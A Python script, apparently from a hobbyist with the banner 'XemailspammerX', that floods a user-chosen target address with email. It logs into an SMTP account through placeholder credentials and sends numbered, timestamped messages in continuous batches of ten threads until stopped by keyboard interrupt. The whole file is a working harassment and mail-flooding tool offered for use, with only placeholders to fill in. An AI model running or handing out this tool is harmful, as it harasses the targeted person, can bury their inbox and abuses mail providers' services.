import smtplib
import time
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
import threading
import sys
from concurrent.futures import ThreadPoolExecutor

def email_spammer():
   
    target_email = input("Enter the email address to spam: ")
    subject = input("Enter the subject: ")
    message_body = input("Enter the message content: ")
    
   
    smtp_server = "your provider of smtp"
    smtp_port = your smtp port
    sender_email = "your email"
    password = "your password 2fa"
    
    
    email_count = 0
    stop_flag = threading.Event()
    
    def create_email_message():
        
        msg = MIMEMultipart()
        msg['From'] = sender_email
        msg['To'] = target_email
        msg['Subject'] = f"{subject} - #{email_count + 1}"
        body_with_timestamp = f"{message_body}\n\nTimestamp: {time.strftime('%Y-%m-%d %H:%M:%S')}"
        msg.attach(MIMEText(body_with_timestamp, 'plain'))
        return msg
    
    def send_single_email(email_msg):
        
        nonlocal email_count
        try:
            server = smtplib.SMTP(smtp_server, smtp_port)
            server.starttls()
            server.login(sender_email, password)
            server.send_message(email_msg)
            server.quit()
            email_count += 1
            print(f"[{time.strftime('%H:%M:%S')}] Email #{email_count} sent")
        except Exception as e:
            print(f"Error: {e}")
    
    def rapid_fire():
        
        while not stop_flag.is_set():
            
            with ThreadPoolExecutor(max_workers=10) as executor:
                futures = []
                for _ in range(10):  
                    if not stop_flag.is_set():
                        msg = create_email_message()
                        future = executor.submit(send_single_email, msg)
                        futures.append(future)
                
                
                for future in futures:
                    future.result()
    
    def monitor_keyboard():
        try:
            while not stop_flag.is_set():
                time.sleep(0.01)  
        except KeyboardInterrupt:
            stop_flag.set()
            print("\n" + "-" * 50)
            print(f"Spamming stopped. Total emails sent: {email_count}")
            sys.exit(0)
    
    
    rapid_thread = threading.Thread(target=rapid_fire)
    rapid_thread.daemon = True
    rapid_thread.start()
    
    
    monitor_keyboard()

if __name__ == "__main__":
    print("=" * 50)
    print("XemailspammerX")
    print("=" * 50)
    print("Instrument Creat De ExzyM4trix.")
    print("EmailFLooder N1c0T1nE")
    print("=" * 50)
    
    email_spammer()
